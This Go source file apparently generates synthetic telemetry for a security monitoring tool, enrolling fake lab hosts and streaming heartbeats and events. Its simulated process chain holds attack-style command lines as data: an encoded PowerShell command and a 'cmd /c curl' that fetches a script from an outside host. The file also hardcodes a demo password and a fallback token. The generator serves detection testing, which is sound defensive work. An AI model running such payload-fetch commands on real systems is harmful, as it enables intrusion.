// eventgen is the Phase 1 synthetic data generator (locked decision: lab data
// is clearly labeled and never mixed with real telemetry — every event it
// produces is stored with is_synthetic = true).
//
// Flow: log in as the admin demo user → mint an enrollment code → enroll N
// synthetic hosts → stream heartbeats + events through the service plane.
//
// Usage:
//
//	go run ./tools/eventgen -api http://localhost:8080 -hosts 5 -interval 3s
package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"log"
	"math/rand"
	"net/http"
	"os"
	"time"
)

var (
	apiURL   = flag.String("api", envOr("AEGIS_API", "http://localhost:8081"), "API base URL")
	hosts    = flag.Int("hosts", 5, "number of synthetic hosts to enroll")
	interval = flag.Duration("interval", 3*time.Second, "seconds between telemetry batches")
	once     = flag.Bool("once", false, "send a single batch and exit")
)

func envOr(k, d string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return d
}

const demoPassword = "aegis-demo"

var client = &http.Client{Timeout: 15 * time.Second}

func call(method, path, token string, body any) (int, []byte, error) {
	var buf bytes.Buffer
	if body != nil {
		if err := json.NewEncoder(&buf).Encode(body); err != nil {
			return 0, nil, err
		}
	}
	req, err := http.NewRequest(method, *apiURL+path, &buf)
	if err != nil {
		return 0, nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	out := new(bytes.Buffer)
	_, _ = out.ReadFrom(resp.Body)
	return resp.StatusCode, out.Bytes(), nil
}

type hostState struct {
	id       string
	hostname string
	cpu      float64
	mem      float64
	disk     float64
	uptime   int64
}

func main() {
	flag.Parse()
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))

	/* 1. login as the demo admin */
	code, body, err := call("POST", "/api/auth/login", "", map[string]string{
		"email": "t.reyes@corp.local", "password": demoPassword,
	})
	if err != nil {
		log.Fatalf("login: %v", err)
	}
	if code != 200 {
		log.Fatalf("login: HTTP %d %s", code, body)
	}
	var login struct{ Token string `json:"token"` }
	_ = json.Unmarshal(body, &login)
	jwt := login.Token
	log.Printf("authenticated as demo admin")

	/* 2+3. enroll the synthetic hosts — one single-use code per host */
	hostsState := make([]hostState, 0, *hosts)
	runTag := time.Now().UTC().Format("150405")
	for i := 1; i <= *hosts; i++ {
		hostname := fmt.Sprintf("LAB-GEN-%s-%02d", runTag, i)

		code, body, err = call("POST", "/api/enrollment/codes", jwt, map[string]int{"ttlMinutes": 30})
		if err != nil || code != 201 {
			log.Fatalf("enrollment code: HTTP %d %s (%v)", code, body, err)
		}
		var enr struct{ Code string `json:"code"` }
		_ = json.Unmarshal(body, &enr)
		payload := map[string]any{
			"code": enr.Code, "hostname": hostname,
			"ip": fmt.Sprintf("10.30.0.%d", 50+i), "os": "windows",
			"osVersion": "Windows 11 Pro 23H2", "agentVersion": "1.0.0-sim",
			"group": "eventgen-lab",
		}
		code, body, err := call("POST", "/api/enrollment/redeem", "", payload)
		if err != nil || code != 201 {
			log.Fatalf("redeem %s: HTTP %d %s (%v)", hostname, code, body, err)
		}
		var out struct {
			Endpoint   struct{ ID string `json:"id"` } `json:"endpoint"`
			AgentToken string                          `json:"agentToken"`
		}
		_ = json.Unmarshal(body, &out)
		_ = out.AgentToken // one-time token; we use the service plane instead
		hostsState = append(hostsState, hostState{
			id: out.Endpoint.ID, hostname: hostname,
			cpu: 8 + rng.Float64()*30, mem: 35 + rng.Float64()*35, disk: 40 + rng.Float64()*30,
			uptime: int64(3600 + rng.Intn(86400)),
		})
		log.Printf("enrolled %s (%s)", hostname, out.Endpoint.ID)
	}

	/* 4. stream heartbeats + events via the service token */
	svc := envOr("AEGIS_INGEST_TOKEN", "dev-only-ingest-token")
	eventTypes := []string{"host_metrics", "file_write", "net_connect", "process_create", "logon"}
	// process tree for the Phase 4 graph: WINWORD → script → shell chain
	tree := [][3]string{
		{"C:\\Windows\\explorer.exe", "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "quarterly-report.docm"},
		{"C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"},
		{"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "C:\\Windows\\System32\\cmd.exe", "/c curl http://cdn-updates-service.net/p.sh"},
		{"C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\Temp\\rsash.exe", ""},
	}
	round := 0
	for {
		round++
		for i := range hostsState {
			h := &hostsState[i]
			h.uptime += int64(interval.Seconds())
			h.cpu = clamp(h.cpu+rng.NormFloat64()*6, 1, 99)
			h.mem = clamp(h.mem+rng.NormFloat64()*2, 10, 97)
			h.disk = clamp(h.disk+rng.NormFloat64()*0.4, 20, 95)

			hb, _ := json.Marshal(map[string]any{
				"endpointId": h.id, "uptimeSeconds": h.uptime,
				"cpuPct": fl(h.cpu), "memPct": fl(h.mem), "diskPct": fl(h.disk),
				"health": "good",
			})
			req, _ := http.NewRequest("POST", *apiURL+"/api/ingest/heartbeat", bytes.NewReader(hb))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("Authorization", "Bearer "+svc)
			if resp, err := client.Do(req); err != nil || resp.StatusCode != 200 {
				log.Printf("heartbeat %s: %v", h.hostname, err)
				if resp != nil {
					resp.Body.Close()
				}
			}

			var events []map[string]any
			// full kill-chain walk each cycle: explorer → WINWORD → powershell → cmd → rsash
			treeBase := time.Now().UTC().Add(-10 * time.Minute)
			for ti, step := range tree {
				ts := treeBase.Add(time.Duration(ti) * time.Minute)
				events = append(events, map[string]any{"endpointId": h.id, "type": "process_create",
					"ts": ts.Format(time.RFC3339Nano),
					"label": step[1] + " " + step[2],
					"payload": map[string]any{
						"generator": "eventgen", "synthetic": true,
						"Image": step[1], "ParentImage": step[0], "CommandLine": step[2],
						"User": `CORP\svc_backup`,
					}})
			}
			t := eventTypes[rng.Intn(len(eventTypes))]
			events = append(events, map[string]any{"endpointId": h.id, "type": t, "label": labelFor(t, rng), "payload": map[string]any{
				"generator": "eventgen", "synthetic": true, "round": round,
				"cpuPct": fl(h.cpu), "memPct": fl(h.mem), "diskPct": fl(h.disk),
			}})
			batch, _ := json.Marshal(map[string]any{"events": events})
			req, _ = http.NewRequest("POST", *apiURL+"/api/ingest/events", bytes.NewReader(batch))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("Authorization", "Bearer "+svc)
			resp, err := client.Do(req)
			if err != nil {
				log.Printf("ingest %s: %v", h.hostname, err)
				continue
			}
			resp.Body.Close()
			if resp.StatusCode != 200 {
				log.Printf("ingest %s: HTTP %d", h.hostname, resp.StatusCode)
			}
		}
		log.Printf("round %d: heartbeats + events sent for %d hosts", round, len(hostsState))
		if *once {
			return
		}
		time.Sleep(*interval)
	}
}

func clamp(v, lo, hi float64) float64 {
	if v < lo {
		return lo
	}
	if v > hi {
		return hi
	}
	return v
}

func fl(v float64) float32 { return float32(v) }

func labelFor(t string, r *rand.Rand) string {
	switch t {
	case "process_create":
		return "powershell.exe -enc AQBjAHQAaQB2AGkAdAB5AC0AcwBpAG0A (sim)"
	case "net_connect":
		return fmt.Sprintf("tcp 10.30.0.%d:%d -> ingest-gw:443", 50+r.Intn(60), 49000+r.Intn(10000))
	case "file_write":
		return fmt.Sprintf("write %d KB -> C:\\Users\\lab\\AppData\\Local\\temp\\sim-%d.bin", 8+r.Intn(512), r.Intn(9999))
	case "logon":
		return "logon type 2 (interactive) user lab.analyst"
	default:
		return fmt.Sprintf("heartbeat: cpu %d%% mem %d%% disk %d%%", 10+r.Intn(60), 30+r.Intn(50), 40+r.Intn(40))
	}
}
